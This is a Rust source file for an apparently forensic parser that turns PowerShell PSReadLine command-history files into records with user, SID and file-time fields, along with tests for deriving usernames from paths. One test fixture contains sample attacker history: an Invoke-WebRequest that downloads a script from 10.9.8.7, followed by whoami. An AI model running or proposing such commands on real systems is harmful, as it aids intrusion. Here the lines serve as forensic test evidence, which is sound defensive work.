//! PSReadLine: the PowerShell console command history, one file per user.
//!
//! Entry fields:
//!   line           1-based line number in the history file
//!   command        the line as typed; empty for a blank line
//!   path           the history file on the endpoint
//!   username       profile folder the file was found under
//!   user_sid       SID of the account that profile belongs to
//!   file_created   creation time of the history file, UTC epoch ms
//!   file_modified  last-modified time of the history file, UTC epoch ms
//!   file_accessed  last-access time of the history file, UTC epoch ms
//!   file_changed   when the file's record last changed, UTC epoch ms
//!   file_size      size of the history file in bytes
//!
//! The file has no per-command timestamps. A command that spans several
//! lines is stored by PowerShell as several lines, each but the last ending
//! in a backtick, and is reported here the same way.

use forensickle_core::Platform;
use serde_json::{json, Value};

use crate::text::for_each_line;
use crate::{ParseError, Parser, SourceFile};

pub struct PsReadLine;

impl Parser for PsReadLine {
    fn artifact_id(&self) -> &'static str {
        "psreadline"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Windows]
    }

    fn fields(&self) -> &'static [&'static str] {
        &[
            "line",
            "command",
            "path",
            "username",
            "user_sid",
            "file_created",
            "file_modified",
            "file_accessed",
            "file_changed",
            "file_size",
        ]
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let username = username_from_path(&source.original_path);
            for_each_line(source, |line, command| {
                entries.push(json!({
                    "line": line,
                    "command": command,
                    "path": source.original_path,
                    "username": username,
                    "user_sid": source.user_sid,
                    "file_created": source.created,
                    "file_modified": source.modified,
                    "file_accessed": source.accessed,
                    "file_changed": source.changed,
                    "file_size": source.size,
                }));
            })?;
        }
        Ok(entries)
    }
}

/// The user a path is in the home of: the folder name directly under
/// `Users` (Windows, macOS), or under `/home` or `/var/home` (Linux), and
/// `root` for `/root`. Empty for a home elsewhere (a service account's),
/// which the path alone does not tell.
pub(crate) fn username_from_path(path: &str) -> Option<&str> {
    // Linux first: a folder named `users` inside a home is not macOS's.
    if let Some(rest) = path
        .strip_prefix("/home/")
        .or_else(|| path.strip_prefix("/var/home/"))
    {
        return rest.split('/').next().filter(|name| !name.is_empty());
    }
    if path == "/root" || path.starts_with("/root/") {
        return Some("root");
    }
    let mut segments = path.split(['\\', '/']);
    segments.find(|s| s.eq_ignore_ascii_case("users"))?;
    let name = segments.next().filter(|name| !name.is_empty())?;
    // A home has something in it. A file that sits directly in a folder
    // named `users` is no one's home: the directory's own record of an
    // account, `.../Default/users/ada.plist`, was read as the home of a
    // user called `ada.plist`.
    segments.next().map(|_| name)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_history_saved_as_utf16_reads_as_its_utf8_copy_does() {
        let text = "Get-Process\r\n\r\nSet-Content na\u{ef}ve.txt '\u{20ac}5'\r\nwhoami";
        let read = |bytes: &[u8]| {
            let source = crate::text::temp_source("psrl", PATH, bytes);
            PsReadLine.parse(std::slice::from_ref(&source)).unwrap()
        };
        let plain = read(text.as_bytes());
        assert_eq!(plain.len(), 4);
        assert_eq!(
            plain[2]["command"],
            "Set-Content na\u{ef}ve.txt '\u{20ac}5'"
        );
        for bytes in crate::text::as_utf16(text) {
            assert_eq!(read(&bytes), plain);
        }
    }
    #[test]
    fn the_user_is_read_from_a_home_on_each_system() {
        let cases = [
            ("C:\\Users\\jsmith\\NTUSER.DAT", Some("jsmith")),
            ("/Users/ada/Library/x", Some("ada")),
            ("/home/ada/.bashrc", Some("ada")),
            ("/home/ada/users/team/notes", Some("ada")),
            ("/var/home/ada/.zshrc", Some("ada")),
            ("/root/.bashrc", Some("root")),
            ("/root", Some("root")),
            ("/rootfs/x", None),
            ("/usr/share/ollama/.ollama/history", None),
            ("/home/", None),
        ];
        for (path, user) in cases {
            assert_eq!(username_from_path(path), user, "{path}");
        }
    }
    use crate::text::temp_source;

    const PATH: &str =
        "C:\\Users\\jsmith\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt";

    #[test]
    fn one_entry_per_command_with_the_owning_user_and_file_times() {
        let mut source = temp_source(
            "psrl",
            PATH,
            b"\xef\xbb\xbfGet-Process\r\n\r\nInvoke-WebRequest http://10.9.8.7/a.ps1 `\r\n  -OutFile a.ps1\r\nwhoami",
        );
        source.created = Some(1_700_000_000_000);
        source.modified = Some(1_700_000_500_000);
        source.accessed = Some(1_700_000_900_000);
        source.changed = Some(1_700_000_600_000);
        source.size = Some(77);
        source.user_sid = Some("S-1-5-21-1-2-3-1001".to_string());
        let entries = PsReadLine.parse(std::slice::from_ref(&source)).unwrap();

        assert_eq!(entries.len(), 5);
        crate::assert_declared_fields("psreadline", PsReadLine.fields(), &entries);
        assert_eq!(entries[0]["line"], 1);
        assert_eq!(entries[0]["command"], "Get-Process");
        assert_eq!(entries[1]["line"], 2);
        assert_eq!(
            entries[1]["command"], "",
            "a blank line is reported, as the reference tools do"
        );
        assert_eq!(entries[2]["line"], 3);
        assert_eq!(
            entries[3]["command"], "  -OutFile a.ps1",
            "leading whitespace is evidence"
        );
        assert_eq!(entries[4]["command"], "whoami");
        for entry in &entries {
            assert_eq!(entry["path"], PATH);
            assert_eq!(entry["username"], "jsmith");
            assert_eq!(entry["user_sid"], "S-1-5-21-1-2-3-1001");
            assert_eq!(entry["file_created"], 1_700_000_000_000i64);
            assert_eq!(entry["file_modified"], 1_700_000_500_000i64);
            assert_eq!(entry["file_accessed"], 1_700_000_900_000i64);
            assert_eq!(entry["file_changed"], 1_700_000_600_000i64);
            assert_eq!(entry["file_size"], 77);
        }
    }

    #[test]
    fn a_file_directly_in_a_folder_named_users_is_no_ones_home() {
        assert_eq!(
            username_from_path("/private/var/db/dslocal/nodes/Default/users/ada.plist"),
            None
        );
        assert_eq!(username_from_path("/Users/.localized"), None);
        assert_eq!(
            username_from_path("/Users/ada/Library/Preferences/x.plist"),
            Some("ada")
        );
        assert_eq!(username_from_path(r"C:\Users\ada\NTUSER.DAT"), Some("ada"));
    }

    #[test]
    fn username_comes_from_the_profile_folder() {
        assert_eq!(username_from_path(PATH), Some("jsmith"));
        assert_eq!(
            username_from_path("D:/users/Ada Lovelace/x.txt"),
            Some("Ada Lovelace")
        );
        assert_eq!(username_from_path("C:\\Windows\\System32\\x.txt"), None);
        assert_eq!(username_from_path("C:\\Users"), None);
    }
}
